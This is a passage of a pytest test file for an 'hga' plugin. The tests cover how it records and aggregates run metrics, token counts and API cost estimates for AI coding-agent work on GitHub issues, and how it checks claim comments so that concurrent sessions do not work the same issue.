    assert hga.main(["tokens", "--since", at(0).isoformat(), "--until", at(61).isoformat(), "--session", "sess-1"]) == 0
    out = capsys.readouterr().out
    assert "since 10-13 08:00 until 10-13 09:01" in out
    assert "claude-sonnet-5-5: 1 calls" in out
    assert "Report line: 4 API calls · output 165" in out


def test_metrics_record(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    transcripts(tmp_path, hga, monkeypatch)
    state_file(tmp_path, hga, monkeypatch)
    monkeypatch.delenv("CLAUDE_CODE_SESSION_ID", raising=False)
    path, rec = record(hga, capsys, "--difficulty", "medium", "--review-rounds", "2")
    # one file per run, named by the run's start (UTC), under metrics/<owner>/<repo>/
    assert path == str(tmp_path / "kb" / "metrics" / "acme" / "web-app" / "18-20261013T080000Z.json")
    assert rec["schema"] == 1
    assert (rec["repo"], rec["issue"], rec["verb"]) == ("acme/web-app", 18, "fix")
    # the end is step 12's end; the session comes from the state file
    assert (rec["started_at"], rec["ended_at"]) == ("2026-10-13T08:00:00+00:00", "2026-10-13T09:45:00+00:00")
    assert rec["finished"] is True
    assert rec["sessions"] == ["sess-1"]
    assert rec["transcripts"] == {"main": 1, "subagents": 1}
    assert (rec["difficulty"], rec["review_rounds"]) == ("medium", 2)

    assert rec["elapsed"]["wall_s"] == 105 * 60
    assert rec["elapsed"]["review_wait_s"] == 20 * 60
    assert rec["elapsed"]["review_wait_runs"] == 1
    # only the replies within the run: not the one before the start, not the one after the end
    assert rec["tokens"] == {"calls": 5, "output_tokens": 172, "input_tokens": 5,
                             "cache_creation_input_tokens": 0, "cache_read_input_tokens": 0}
    assert set(rec["models"]) == {"claude-opus-5-5", "claude-sonnet-5-5"}
    assert rec["models"]["claude-sonnet-5-5"]["calls"] == 1

    # sections: contiguous windows from each section's first step time; their tokens add up to the total
    secs = {s["title"]: s for s in rec["sections"]}
    assert [s["title"] for s in rec["sections"]] == ["Prepare", "Build", "Review", "Finish"]
    assert (secs["Build"]["from"], secs["Build"]["to"]) == ("2026-10-13T08:10:00+00:00", "2026-10-13T08:45:00+00:00")
    assert secs["Finish"]["steps"] == [9, 12]
    assert [s["tokens"]["output_tokens"] for s in rec["sections"]] == [10, 100, 55, 7]
    assert sum(s["tokens"]["calls"] for s in rec["sections"]) == rec["tokens"]["calls"]
    assert sum(s["elapsed"]["wall_s"] for s in rec["sections"]) == rec["elapsed"]["wall_s"]
    assert secs["Review"]["elapsed"]["review_wait_s"] == 20 * 60
    assert set(secs["Review"]["models"]) == {"claude-opus-5-5", "claude-sonnet-5-5"}

    assert rec["steps"][6] == {"step": 6, "name": "Live test", "state": "skipped", "started_at": None,
                               "ended_at": "2026-10-13T08:40:00+00:00"}
    assert rec["steps"][3]["state"] is None
    assert rec["five_hour"] == {
        "scope": "account",
        "start": {"at": "2026-10-13T08:00:00+00:00", "percent_used": 21.5},
        "end": {"at": "2026-10-13T09:45:00+00:00", "percent_used": 48.25},
    }

    # the record validates in the knowledge base, without warnings
    validate = load("validate_kb", "knowledge/scripts/validate_kb.py")
    assert validate.check(tmp_path / "kb", date(2026, 10, 15)) == ([], [])


def test_metrics_record_reruns_keep_apart(hga, tmp_path, monkeypatch, capsys):
    (tmp_path / "kb").mkdir()
    transcripts(tmp_path, hga, monkeypatch)
    state_file(tmp_path, hga, monkeypatch)
    first, _ = record(hga, capsys)
    again, _ = record(hga, capsys)
    assert again == first  # the same run again: the same file, rewritten
    state_file(tmp_path, hga, monkeypatch, start=200)  # a later run of the same issue
    later, _ = record(hga, capsys, "--until", at(260).isoformat())
    assert later != first
    assert len(list((tmp_path / "kb" / "metrics").rglob("*.json"))) == 2


def test_metrics_record_from_an_older_state_file(hga, tmp_path, monkeypatch, capsys):
    # no step times, no five-hour snapshots, no transcript: wall clock only, still a valid record
    (tmp_path / "kb").mkdir()
    monkeypatch.setattr(hga, "PROJECTS_DIR", tmp_path / "projects")
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    write(tmp_path / "issue" / "acme-web-app-18.json", {
        "issue": "acme/web-app#18", "verb": "fix", "startedAt": ms(0), "updatedAt": ms(30), "session": "gone",
        "steps": [{"state": "done", "evidence": "ok"}] + [None] * 12,
    })
    assert hga.main(["metrics-record", "acme/web-app", "18", "--until", at(30).isoformat()]) == 0
    captured = capsys.readouterr()
    assert "no transcript" in captured.err
    rec = json.loads(open(captured.out.strip(), encoding="utf-8").read())
    assert rec["finished"] is False
    assert rec["elapsed"]["wall_s"] == 30 * 60 and rec["elapsed"]["active_s"] is None
    assert rec["tokens"] is None and rec["models"] == {}
    # without step times the whole run falls into the first section
    assert [s["elapsed"]["wall_s"] for s in rec["sections"]] == [30 * 60, 0, 0, 0]
    assert rec["five_hour"] == {"scope": "account", "start": None, "end": None}


def test_metrics_record_needs_the_state_file_and_the_knowledge_base(hga, tmp_path, monkeypatch, capsys):
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    assert hga.main(["metrics-record", "acme/web-app", "18"]) == 4
    assert "no issue pane state file" in capsys.readouterr().err
    state_file(tmp_path, hga, monkeypatch)
    assert hga.main(["metrics-record", "acme/web-app", "18"]) == 4
    assert "run /hga:init" in capsys.readouterr().err
    assert not (tmp_path / "kb").exists()


def test_section_bounds_clamp_out_of_order_steps(hga):
    steps = [None] * 13
    steps[5] = step("done", 50, 60)
    steps[7] = step("done", 30, 40)  # reported before the build started
    bounds = hga.section_bounds(steps, at(0), at(100))
    assert bounds == [(at(0), at(30)), (at(30), at(30)), (at(30), at(100)), (at(100), at(100))]


# --- metrics aggregate -------------------------------------------------------------------------


def tok(inp, out, cw=0, cr=0, calls=1):
    return {"calls": calls, "output_tokens": out, "input_tokens": inp,
            "cache_creation_input_tokens": cw, "cache_read_input_tokens": cr}


def a_record(repo="acme/web-app", issue=7, started="2026-10-01T09:00:00+02:00", **over):
    opus = tok(1_000_000, 100_000, 200_000, 2_000_000, calls=40)
    sonnet = tok(500_000, 50_000, calls=10)
    rec = {
        "schema": 1, "repo": repo, "issue": issue, "verb": "fix", "started_at": started,
        "ended_at": "2026-10-01T10:30:00+02:00", "finished": True, "difficulty": "hard", "review_rounds": 3,
        "elapsed": {"wall_s": 5400, "active_s": 4000, "review_wait_s": 600, "review_wait_runs": 1, "pause_s": 800,
                    "pauses": []},
        "tokens": tok(1_500_000, 150_000, 200_000, 2_000_000, calls=50),
        "models": {"claude-opus-5-5": opus, "claude-sonnet-5-5": sonnet},
        "sections": [
            {"title": "Prepare", "steps": [0, 4], "elapsed": {"wall_s": 600, "active_s": 500},
             "tokens": tok(0, 0, calls=0), "models": {}},
            {"title": "Build", "steps": [5, 6], "elapsed": {"wall_s": 3000, "active_s": 2500},
             "tokens": opus, "models": {"claude-opus-5-5": opus}},
            {"title": "Review", "steps": [7, 8], "elapsed": {"wall_s": 1500, "active_s": 800, "review_wait_s": 600},
             "tokens": sonnet, "models": {"claude-sonnet-5-5": sonnet}},
            {"title": "Finish", "steps": [9, 12], "elapsed": {"wall_s": 300, "active_s": 200},
             "tokens": tok(0, 0, calls=0), "models": {}},
        ],
        "steps": [],
        "five_hour": {"scope": "account", "start": {"at": started, "percent_used": 10},
                      "end": {"at": "2026-10-01T10:30:00+02:00", "percent_used": 35.5}},
    }
    rec.update(over)
    return rec


def metrics_kb(tmp_path):
    m = tmp_path / "kb" / "metrics"
    write(m / "acme" / "web-app" / "7-20261001T070000Z.json", a_record())
    write(m / "acme" / "web-app" / "9-20261005T070000Z.json",
          a_record(issue=9, started="2026-10-05T09:00:00+02:00", tokens=None, models={}, difficulty=None))
    write(m / "acme" / "api" / "3-20260920T070000Z.json", a_record(repo="acme/api", issue=3,
                                                                     started="2026-09-20T09:00:00+02:00"))
    write(m / "acme" / "api" / "4-20260921T070000Z.json", {"schema": 2, "repo": "acme/api"})
    (m / "acme" / "api" / "5-20260922T070000Z.json").write_text("{not json", encoding="utf-8")
    write(tmp_path / "kb" / "metrics" / "README.md", {})  # not a record: ignored by name
    return m


def metrics_out(hga, capsys, *args):
    assert hga.main(["metrics", *args]) == 0
    captured = capsys.readouterr()
    return json.loads(captured.out), captured.err


def test_api_cost_from_the_price_table(hga):
    # longest prefix wins: Opus 5.5 is not priced as Opus 5, dated or suffixed ids still match
    assert hga.api_price("claude-opus-5-5") == (4.0, 20.0, 5.0, 0.2)
    assert hga.api_price("claude-opus-5") == (5.0, 25.0, 6.25, 0.5)
    assert hga.api_price("claude-sonnet-4-5-20250929") == (3.0, 15.0, 3.75, 0.3)
    assert hga.api_price("<synthetic>") is None
    # 1M input × $4 + 0.1M output × $20 + 0.2M cache write × $5 + 2M cache read × $0.20
    assert hga.api_cost("claude-opus-5-5", tok(1_000_000, 100_000, 200_000, 2_000_000)) == pytest.approx(7.4)
    assert hga.api_cost("unknown-model", tok(1, 1)) is None


# The Claude prices as the dict in hga_issue.py held them before prices.json (#144), at b9cd06a.
OLD_CLAUDE_PRICES = {
    "claude-fable-5-2": (8.0, 40.0, 10.0, 0.2), "claude-mythos-5-2": (8.0, 40.0, 10.0, 0.2),
    "claude-fable-5-1": (10.0, 50.0, 12.5, 0.25), "claude-mythos-5-1": (10.0, 50.0, 12.5, 0.25),
    "claude-fable-5": (10.0, 50.0, 12.5, 1.0), "claude-mythos-5": (10.0, 50.0, 12.5, 1.0),
    "claude-opus-5-5": (4.0, 20.0, 5.0, 0.2), "claude-opus-5": (5.0, 25.0, 6.25, 0.5),
    "claude-opus-4-8": (5.0, 25.0, 6.25, 0.5), "claude-opus-4-7": (5.0, 25.0, 6.25, 0.5),
    "claude-opus-4-6": (5.0, 25.0, 6.25, 0.5), "claude-opus-4-5": (5.0, 25.0, 6.25, 0.5),
    "claude-sonnet-5-5": (2.0, 10.0, 2.5, 0.1), "claude-sonnet-5": (2.0, 10.0, 2.5, 0.2),
    "claude-sonnet-4": (3.0, 15.0, 3.75, 0.3), "claude-haiku-5-5": (0.1, 0.5, 0.125, 0.01),
    "claude-haiku-4-5": (1.0, 5.0, 1.25, 0.1),
}
PRICES_FILE = Path(__file__).resolve().parents[2] / "plugins" / "hga" / "skills" / "issue" / "scripts" / "prices.json"


def test_prices_live_in_the_data_file_with_the_old_claude_values(hga):
    data = json.loads(PRICES_FILE.read_text(encoding="utf-8"))
    claude = {k: v for k, v in data["models"].items() if v["provider"] == "anthropic"}
    assert set(claude) == set(OLD_CLAUDE_PRICES)
    for prefix, price in OLD_CLAUDE_PRICES.items():
        assert hga.api_price(prefix) == price, prefix
    for name, provider in data["providers"].items():
        assert re.fullmatch(r"\d{4}-\d{2}-\d{2}", provider["as_of"]) and provider["source"].startswith("https://"), name
    assert not hasattr(hga, "API_PRICES") and not hasattr(hga, "API_PRICES_AS_OF")


def test_gpt_models_that_codex_records_are_priced_from_openai(hga):
    data = json.loads(PRICES_FILE.read_text(encoding="utf-8"))
    assert data["providers"]["openai"]["source"].startswith("https://developers.openai.com/api/docs/pricing")
    # gpt-6.2-sol is what Codex wrote into its rollouts; (input, output, 30m cache write, cached input)
    assert hga.api_price("gpt-6.2-sol") == (2.0, 10.0, 2.5, 0.1)
    assert hga.api_price("gpt-6-sol") == (2.0, 10.0, 2.5, 0.2)  # not the 6.2 price by a shorter prefix
    assert hga.api_cost("gpt-6.2-sol", tok(1_000_000, 100_000, 0, 2_000_000)) == pytest.approx(3.2)


def test_a_user_override_adds_and_replaces_entries(hga, tmp_path, capsys):
    write(tmp_path / "prices.json", {"providers": {"acme": {"as_of": "2026-12-01", "source": "https://acme.test/p"}},
                                     "models": {"claude-opus-5-5": {"provider": "anthropic", "input": 1, "output": 2,
                                                                    "cache_write": 3, "cache_read": 4},
                                                "acme-coder": {"provider": "acme", "input": 1, "output": 1,
                                                               "cache_write": 1, "cache_read": 1}}})
    assert hga.api_price("claude-opus-5-5") == (1.0, 2.0, 3.0, 4.0)  # replaced
    assert hga.api_price("acme-coder-2") == (1.0, 1.0, 1.0, 1.0)  # added
    assert hga.api_price("claude-opus-5") == (5.0, 25.0, 6.25, 0.5)  # the rest stays
    metrics_kb(tmp_path)
    _rows, err = metrics_out(hga, capsys, "--repo", "acme/web-app", "--cost")
    assert "override" in err and str(tmp_path / "prices.json") in err


def test_an_unknown_model_stays_unpriced_and_is_named(hga, tmp_path, capsys):
    assert hga.api_price("codex-auto-review") is None and hga.api_cost("codex-auto-review", tok(5, 5)) is None
    m = tmp_path / "kb" / "metrics"
    write(m / "acme" / "web-app" / "7-20261001T070000Z.json",
          a_record(models={"claude-opus-5-5": tok(1_000_000, 0), "gpt-6.2-sol": tok(1_000_000, 0),
                           "codex-auto-review": tok(10, 10)}, sections=[]))
    rows, err = metrics_out(hga, capsys, "--cost")
    assert "no API price for codex-auto-review:" in err  # only the unknown one: the GPT model is priced now
    # Opus 1M × $4 + GPT-6.2 sol 1M × $2; the unknown model adds nothing, not zero-priced tokens
    assert [r["api_cost_usd_est"] for r in rows if r["kind"] == "run"] == [6.0]


@pytest.mark.parametrize("content", ["{not json", '{"models": {"x": {"provider": "anthropic", "input": 1}}}',
                                     '{"models": []}', '{"models": {"x": {"provider": "anthropic", "input": -1, '
                                     '"output": 1, "cache_write": 1, "cache_read": 1}}}',
                                     '{"models": {"x": {"provider": "anthropic", "input": NaN, '
                                     '"output": 1, "cache_write": 1, "cache_read": 1}}}',
                                     '{"models": {"x": {"provider": "anthropic", "input": Infinity, '
                                     '"output": 1, "cache_write": 1, "cache_read": 1}}}',
                                     '{"models": {"x": {"provider": "anthropic", "input": 1' + "0" * 400 + ', '
                                     '"output": 1, "cache_write": 1, "cache_read": 1}}}',
                                     '{"models": {"x": {"provider": "nobody", "input": 1, '
                                     '"output": 1, "cache_write": 1, "cache_read": 1}}}'])
def test_a_malformed_price_file_is_an_error_naming_the_file(hga, tmp_path, content):
    (tmp_path / "prices.json").write_text(content, encoding="utf-8")
    with pytest.raises(SystemExit) as e:
        hga.api_price("claude-opus-5-5")
    assert str(tmp_path / "prices.json") in str(e.value)


def test_a_price_file_with_a_bom_reads_like_one_without(hga, tmp_path):
    body = json.dumps({"models": {"bom-model": {"provider": "anthropic", "input": 1, "output": 2,
                                                "cache_write": 3, "cache_read": 4}}})
    (tmp_path / "prices.json").write_bytes(b"\xef\xbb\xbf" + body.encode("utf-8"))
    assert hga.api_price("bom-model") == (1.0, 2.0, 3.0, 4.0)


def test_the_cost_note_names_the_providers_dates_and_the_haiku_limit(hga, tmp_path, capsys):
    data = json.loads(PRICES_FILE.read_text(encoding="utf-8"))
    m = tmp_path / "kb" / "metrics"
    write(m / "acme" / "web-app" / "7-20261001T070000Z.json",
          a_record(models={"claude-opus-5-5": tok(1, 1), "gpt-6.2-sol": tok(1, 1)}, sections=[]))
    _rows, err = metrics_out(hga, capsys, "--cost")
    note = next(line for line in err.splitlines() if line.startswith("note: api_cost_usd_est"))
    for name in ("anthropic", "openai"):
        assert data["providers"][name]["as_of"] in note and name in note.lower()
    assert "272K" in note and "Haiku 5.5" not in note  # only the limits of the models that were priced
    assert "override" not in note


def test_the_cost_note_names_haiku_only_when_haiku_was_priced(hga, tmp_path, capsys):
    m = tmp_path / "kb" / "metrics"
    write(m / "acme" / "web-app" / "7-20261001T070000Z.json",
          a_record(models={"claude-haiku-5-5": tok(1, 1)}, sections=[]))
    _rows, err = metrics_out(hga, capsys, "--cost")
    assert "Haiku 5.5 at its rate for prompts up to 100K tokens" in err and "272K" not in err


def test_an_unused_override_is_not_named_and_its_dates_stay_its_own(hga, tmp_path, capsys):
    write(tmp_path / "prices.json", {"providers": {"anthropic": {"as_of": "2027-01-15", "source": "https://x.test"}},
                                     "models": {"claude-haiku-5-5": {"provider": "anthropic", "input": 1, "output": 1,
                                                                     "cache_write": 1, "cache_read": 1}}})
    m = tmp_path / "kb" / "metrics"
    write(m / "acme" / "web-app" / "7-20261001T070000Z.json",
          a_record(models={"claude-opus-5-5": tok(1, 1)}, sections=[]))
    _rows, err = metrics_out(hga, capsys, "--cost")
    shipped = json.loads(PRICES_FILE.read_text(encoding="utf-8"))["providers"]["anthropic"]["as_of"]
    assert f"anthropic {shipped}" in err and "2027-01-15" not in err  # Opus is still the shipped table's price
    assert "override" not in err


def test_metrics_rows_per_run_section_and_model(hga, tmp_path, capsys):
    metrics_kb(tmp_path)
    rows, err = metrics_out(hga, capsys, "--repo", "ACME/Web-App", "--cost")
    assert {r["repo"] for r in rows} == {"acme/web-app"}
    runs = [r for r in rows if r["kind"] == "run"]
    assert [r["issue"] for r in runs] == [7, 9]  # by start
    run = runs[0]
    assert run["run"] == "acme/web-app/7-20261001T070000Z"
    assert (run["date"], run["difficulty"], run["review_rounds"], run["finished"]) == ("2026-10-01", "hard", 3, True)
    assert (run["wall_s"], run["active_s"], run["review_wait_s"], run["pause_s"]) == (5400, 4000, 600, 800)
    assert run["total_tokens"] == 1_500_000 + 150_000 + 200_000 + 2_000_000
    assert (run["five_hour_start_pct"], run["five_hour_end_pct"]) == (10, 35.5)
    assert run["section"] is None and run["model"] is None
    # the run's estimate is the sum of its models': Opus 7.4 + Sonnet (0.5 × 2 + 0.05 × 10) 1.5
    assert run["api_cost_usd_est"] == 8.9

    secs = [r for r in rows if r["kind"] == "section" and r["issue"] == 7]
    assert [(s["section"], s["section_index"]) for s in secs] == [("Prepare", 0), ("Build", 1), ("Review", 2), ("Finish", 3)]
    assert [s["wall_s"] for s in secs] == [600, 3000, 1500, 300]
    assert [s["api_cost_usd_est"] for s in secs] == [None, 7.4, 1.5, None]
    assert secs[2]["review_wait_s"] == 600 and secs[0]["review_wait_s"] is None
    assert secs[0]["five_hour_start_pct"] is None  # account context only on the run row

    models = [r for r in rows if r["kind"] == "model" and r["issue"] == 7]
    assert [(m["section"], m["model"], m["api_cost_usd_est"]) for m in models] == [
        ("Build", "claude-opus-5-5", 7.4), ("Review", "claude-sonnet-5-5", 1.5)]
    assert models[0]["wall_s"] is None and models[0]["calls"] == 40

    # a run without a transcript: no tokens, no estimate, still a row
    no_tok = runs[1]
    assert no_tok["total_tokens"] is None and no_tok["api_cost_usd_est"] is None
    assert "API list prices" in err and "not what a subscription costs" in err


def test_metrics_lead_time_without_pauses(hga, tmp_path, capsys):
    m = tmp_path / "kb" / "metrics" / "acme" / "web-app"
    write(m / "7-20261001T070000Z.json", a_record())
    no_transcript = {"wall_s": 7200, "active_s": None, "review_wait_s": None, "review_wait_runs": None,
                     "pause_s": None, "pauses": []}
    write(m / "8-20261002T070000Z.json", a_record(issue=8, started="2026-10-02T09:00:00+02:00",
                                                  elapsed=no_transcript, sections=[]))
    write(m / "9-20261003T070000Z.json", a_record(issue=9, started="2026-10-03T09:00:00+02:00", elapsed={},
                                                  sections=[]))
    rows, _ = metrics_out(hga, capsys)
    runs = {r["issue"]: r for r in rows if r["kind"] == "run"}
    assert runs[7]["lead_s"] == 5400 - 800  # a run with a pause
    assert runs[8]["lead_s"] == 7200  # no transcript: no pause measured, lead = wall
    assert runs[9]["lead_s"] is None  # no wall time, no lead time
    secs = [r for r in rows if r["kind"] == "section" and r["issue"] == 7]
    assert [s["lead_s"] for s in secs] == [600, 3000, 1500, 300]  # sections without pause_s
    assert all(r["lead_s"] is None for r in rows if r["kind"] == "model")


def test_metrics_skips_unknown_schemas_and_bad_files(hga, tmp_path, capsys):
    metrics_kb(tmp_path)
    rows, err = metrics_out(hga, capsys)
    assert {r["run"] for r in rows if r["kind"] == "run"} == {
        "acme/api/3-20260920T070000Z", "acme/web-app/7-20261001T070000Z", "acme/web-app/9-20261005T070000Z"}
    assert "skipped 1 record(s) with an unknown schema (2)" in err
    assert "5-20260922T070000Z.json" in err
    assert "api_cost_usd_est" not in rows[0]  # the estimate only on request
    assert "API list prices" not in err


def test_metrics_reads_a_record_that_starts_with_a_bom(hga, tmp_path, capsys):
    # #124: validate_kb.py accepts such a record, so the dashboard must not skip it
    path = tmp_path / "kb" / "metrics" / "acme" / "web-app" / "7-20261001T070000Z.json"
    write(path, a_record())
    path.write_bytes(b"\xef\xbb\xbf" + path.read_bytes())
    rows, err = metrics_out(hga, capsys)
    assert [r["issue"] for r in rows if r["kind"] == "run"] == [7]
    assert "skipped" not in err


def test_metrics_period_filter(hga, tmp_path, capsys):
    metrics_kb(tmp_path)
    rows, _ = metrics_out(hga, capsys, "--since", "2026-10-01", "--until", "2026-10-01")
    assert {r["run"] for r in rows} == {"acme/web-app/7-20261001T070000Z"}
    rows, _ = metrics_out(hga, capsys, "--until", "2026-09-30")
    assert {r["repo"] for r in rows} == {"acme/api"}
    with pytest.raises(SystemExit, match="YYYY-MM-DD"):
        hga.main(["metrics", "--since", "1 October"])


def test_metrics_csv(hga, tmp_path, capsys):
    metrics_kb(tmp_path)
    assert hga.main(["metrics", "--format", "csv", "--cost", "--repo", "acme/api"]) == 0
    lines = capsys.readouterr().out.splitlines()
    header = lines[0].split(",")
    assert header[:3] == ["kind", "run", "repo"] and header[-1] == "api_cost_usd_est"
    first = dict(zip(header, lines[1].split(",")))
    assert (first["kind"], first["finished"], first["section"], first["api_cost_usd_est"]) == ("run", "true", "", "8.9")
    assert len(lines) == 1 + 1 + 4 + 2  # header, run, sections, section × model


def test_metrics_empty_and_without_knowledge_base(hga, tmp_path, capsys):
    assert hga.main(["metrics"]) == 4
    assert "run /hga:init" in capsys.readouterr().err
    (tmp_path / "kb").mkdir()
    assert metrics_out(hga, capsys)[0] == []
    assert hga.main(["metrics", "--format", "csv"]) == 0
    assert capsys.readouterr().out.startswith("kind,run,repo,")


def test_metrics_reads_what_metrics_record_writes(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    transcripts(tmp_path, hga, monkeypatch)
    state_file(tmp_path, hga, monkeypatch)
    monkeypatch.delenv("CLAUDE_CODE_SESSION_ID", raising=False)
    record(hga, capsys, "--difficulty", "medium", "--review-rounds", "2")
    rows, _ = metrics_out(hga, capsys, "--cost")
    run = rows[0]
    assert (run["kind"], run["run"], run["wall_s"], run["calls"]) == ("run", "acme/web-app/18-20261013T080000Z", 6300, 5)
    sections = [r for r in rows if r["kind"] == "section"]
    models = [r for r in rows if r["kind"] == "model"]
    assert sum(s["calls"] for s in sections) == sum(m["calls"] for m in models) == run["calls"]
    assert sum(s["api_cost_usd_est"] or 0 for s in sections) == pytest.approx(run["api_cost_usd_est"])
    assert sum(m["api_cost_usd_est"] for m in models) == pytest.approx(run["api_cost_usd_est"])


# --- claim check ---------------------------------------------------------------------------------


def comment(cid, minutes, body, user="bot-account"):
    return {"id": cid, "created_at": at(minutes).isoformat().replace("+00:00", "Z"), "body": body, "user": user,
            "url": f"https://github.com/acme/web-app/issues/18#issuecomment-{cid}"}


def claims(hga, *comments):
    return hga.parse_claims(list(comments))


def check(hga, *, status="Todo", assignees=(), me="bot-account", cl=(), tag="aaaa1111", now=0, verb="fix",
          since=None):
    return hga.claim_check(status=status, assignees=list(assignees), me=me, claims=list(cl), tag=tag, now=at(now),
                           verb=verb, since=None if since is None else at(since))


def test_parse_claims_reads_the_session_tag_and_skips_withdrawn(hga):
    cl = claims(hga,
                comment(3, 5, "Claimed · fix · agent · session bbbb2222\nmore"),
                comment(2, 5, "Claimed · fix · agent · session aaaa1111-and-the-rest"),
                comment(1, 1, "Withdrawn · fix · agent · session cccc3333 — earlier claim: …"),
                comment(4, 9, "a reply that mentions Claimed · fix"),
                comment(5, 10, "claimed · implement · a person"))
    # oldest first; the same second is ordered by GitHub's comment id
    assert [(c["id"], c["session"]) for c in cl] == [(2, "aaaa1111"), (3, "bbbb2222"), (5, None)]


def test_claim_check_free(hga):
    code, lines = check(hga, assignees=["bot-account"], cl=claims(
        hga, comment(1, -60 * 30, "Claimed · fix · old run · session dddd4444")))
    # assigned to this very account (parallel sessions share it), and a claim older than a day: still free
    assert code == 0
    assert lines[-1].startswith("Verdict: free")
    assert "Session: aaaa1111" in lines
    assert f"Read back from: {at(-1).timestamp():.0f} " in "\n".join(lines)


@pytest.mark.parametrize("kw, reason", [
    ({"status": "In Progress"}, "Status In Progress"),
    ({"status": "in progress"}, "Status in progress"),
    ({"status": "Done"}, "only verify / re-verify"),
    ({"status": "In Review"}, "only verify / re-verify"),
    ({"assignees": ["alice", "bot-account"]}, "assigned to alice"),
    ({"cl": "recent"}, "claimed by bot-account"),
])
def test_claim_check_taken(hga, kw, reason):
    if kw.get("cl") == "recent":  # yesterday evening, outside a Slack read of today: still taken
        kw["cl"] = claims(hga, comment(1, -60 * 14, "Claimed · fix · agent · session bbbb2222"))
    code, lines = check(hga, **kw)
    assert code == 5
    assert lines[-1].startswith("Verdict: taken") and reason in lines[-1]


def test_claim_check_done_is_free_for_a_verification(hga):
    assert check(hga, status="Done", verb="re-verify")[0] == 0


def test_claim_check_configured_status_names(hga, tmp_path):
    write(tmp_path / "kb" / "hga.config.json", {"github": {"statuses": {"in_progress": "Doing", "done": "Shipped"}}})
    hga.CFG = {}
    code, lines = check(hga, status="Doing")
    assert code == 5 and "Status Doing" in lines[-1]
    assert check(hga, status="Shipped")[0] == 5
    assert check(hga, status="Shipped", verb="verify")[0] == 0
    # the label path keeps its fixed names
    assert check(hga, status="In Progress")[0] == 5


def test_claim_check_own_latest_claim_continues(hga):
    code, lines = check(hga, status="In Progress", cl=claims(hga, comment(1, -5, "Claimed · fix · a · session aaaa1111")))
    assert code == 0 and lines[-1].startswith("Verdict: yours")


def test_claim_check_resumed_run_that_lost_the_race_withdraws(hga):
    other = comment(1, -6, "Claimed · fix · agent · session bbbb2222")
    mine = comment(2, -5, "Claimed · fix · agent · session aaaa1111")
    # this session's claim is the latest, but the other session posted first: it won
    code, lines = check(hga, status="In Progress", cl=claims(hga, other, mine))
    assert code == 5 and lines[-1].startswith("Verdict: later") and "session bbbb2222" in lines[1]
    # a later claim of another session does not take it from the first one
    later = comment(3, -4, "Claimed · fix · agent · session bbbb2222")
    assert check(hga, status="In Progress", cl=claims(hga, mine, later))[0] == 0
    # a claim more than a day before this session's is a dead run's: it does not count
    stale = comment(0, -60 * 30, "Claimed · fix · agent · session cccc3333")
    assert check(hga, status="In Progress", cl=claims(hga, stale, mine))[0] == 0


def test_claim_read_back_first_and_later(hga):
    mine = comment(10, 2, "Claimed · fix · agent · session aaaa1111")
    other = comment(11, 2, "Claimed · fix · agent · session bbbb2222")
    old = comment(5, -30, "Claimed · fix · agent · session cccc3333")  # before the window: the check saw it
    # this session posted first (same second, lower id): it keeps the issue
    code, lines = check(hga, cl=claims(hga, old, mine, other), since=0)
    assert code == 0 and lines[-1].startswith("Verdict: first")
    assert lines[0] == f"Your claim: {mine['url']} (comment id 10)"
    # the other session was first: this one withdraws
    code, lines = check(hga, tag="bbbb2222", cl=claims(hga, old, mine, other), since=0)
    assert code == 5
    assert lines[1].startswith("Earlier claim: ") and "session aaaa1111" in lines[1]
    assert lines[-1].startswith("Verdict: later")
    # a claim without a session tag (a person, an older plugin) counts as another session's
    hand = comment(9, 1, "Claimed · fix · a person")
    assert check(hga, cl=claims(hga, hand, mine), since=0)[0] == 5


def test_claim_read_back_needs_the_own_claim(hga):
    code, lines = check(hga, cl=claims(hga, comment(1, 2, "Claimed · fix · x · session bbbb2222")), since=0)
    assert code == 4 and "post it first" in lines[-1]
    assert check(hga, tag=None, cl=[], since=0)[0] == 4


def fake_claim_api(hga, monkeypatch, comments, assignees=(), board=None, me="bot-account"):
    def gh(*args):
        if args[:2] == ("api", "user"):
            return me + "\n"
        if args[1] == "--paginate":
            return "".join(json.dumps(c) + "\n" for c in comments)
        return json.dumps(list(assignees))
    monkeypatch.setattr(hga, "gh", gh)
    monkeypatch.setattr(hga, "issue_items", lambda repo, num: {"title": "t18", "state": "OPEN", **issue(18, board=board)})
    monkeypatch.setattr(hga.time, "sleep", lambda s: None)


def test_cli_claim_check_before_and_after(hga, monkeypatch, capsys):
    write(hga.Path(hga.cfg()["knowledge_dir"]) / "hga.config.json", {"github": {"project": "Eng"}})
    hga.CFG = {}
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", "aaaa1111-2222-3333")
    fake_claim_api(hga, monkeypatch, [], board="In Progress")
    assert hga.main(["claim-check", "acme/web-app", "18"]) == 5
    assert "Verdict: taken — Status In Progress" in capsys.readouterr().out

    now = datetime.now(timezone.utc)
    mine = {"id": 7, "created_at": now.isoformat(), "body": "Claimed · fix · agent · session aaaa1111",
            "user": "bot-account", "url": "u7"}
    fake_claim_api(hga, monkeypatch, [mine], board="Todo")
    since = f"{(now - timedelta(minutes=1)).timestamp():.0f}"
    assert hga.main(["claim-check", "acme/web-app", "18", "--since", since]) == 0
    out = capsys.readouterr().out
    assert out.startswith("acme/web-app#18: t18 · issue: OPEN")
    assert "Your claim: u7 (comment id 7)" in out and "Verdict: first" in out
    assert hga.main(["claim-check", "acme/web-app", "18", "--since", (now - timedelta(minutes=1)).isoformat()]) == 0


# --- run start marker and outcomes ---------------------------------------------------------------


def test_metrics_start_marker_is_replaced_by_the_record(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    transcripts(tmp_path, hga, monkeypatch)
    state_file(tmp_path, hga, monkeypatch)
    monkeypatch.delenv("CLAUDE_CODE_SESSION_ID", raising=False)
    assert hga.main(["metrics-start", "acme/web-app", "18"]) == 0
    path = capsys.readouterr().out.strip()
    marker = json.loads(open(path, encoding="utf-8").read())
    assert (marker["schema"], marker["stage"], marker["finished"], marker["ended_at"]) == (1, "started", False, None)
    assert (marker["started_at"], marker["sessions"], marker["verb"]) == ("2026-10-13T08:00:00+00:00", ["sess-1"], "fix")
    validate = load("validate_kb", "knowledge/scripts/validate_kb.py")
    assert validate.check(tmp_path / "kb", date(2026, 10, 15)) == ([], [])

